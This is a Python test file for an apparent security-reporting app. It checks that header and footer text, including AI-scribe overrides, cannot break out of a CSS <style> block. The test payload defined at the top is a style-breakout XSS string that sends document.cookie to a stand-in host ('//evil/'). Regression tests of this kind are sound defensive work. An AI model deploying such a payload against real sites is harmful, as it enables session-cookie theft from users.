"""Audit H2: exec-report running-header CSS must not let a header/footer value break
out of the <style> element. The value flows into a CSS content:"…" string that is
emitted inside <style>…</style>; the byte sequence </style> would terminate the
element and inject markup, so < and > must be CSS-escaped (\\3c / \\3e)."""
from src.api.routes.exec_report import _exec_page_css

_PAYLOAD = 'Acme </style><script>fetch("//evil/"+document.cookie)</script>'


def test_style_breakout_is_escaped_in_header():
    css = _exec_page_css(_PAYLOAD, "CONFIDENTIAL", pdf_mode=False)
    assert "</style>" not in css          # the element cannot be terminated
    assert "<script>" not in css          # no raw markup injected
    assert "\\3c " in css                  # '<' survives as a CSS escape (renders visually)


def test_style_breakout_via_ai_scribe_overrides():
    css = _exec_page_css("Acme", "CONFIDENTIAL", pdf_mode=False,
                         overrides={"header_text": _PAYLOAD,
                                    "footer_left": _PAYLOAD,
                                    "footer_center": _PAYLOAD})
    assert "</style>" not in css
    assert "<script>" not in css


def test_benign_name_still_renders_css():
    css = _exec_page_css("Acme Corp Pentest", "CONFIDENTIAL", pdf_mode=False)
    assert "@page" in css                  # normal path unaffected
    assert "Acme Corp Pentest" in css      # benign text passes through untouched
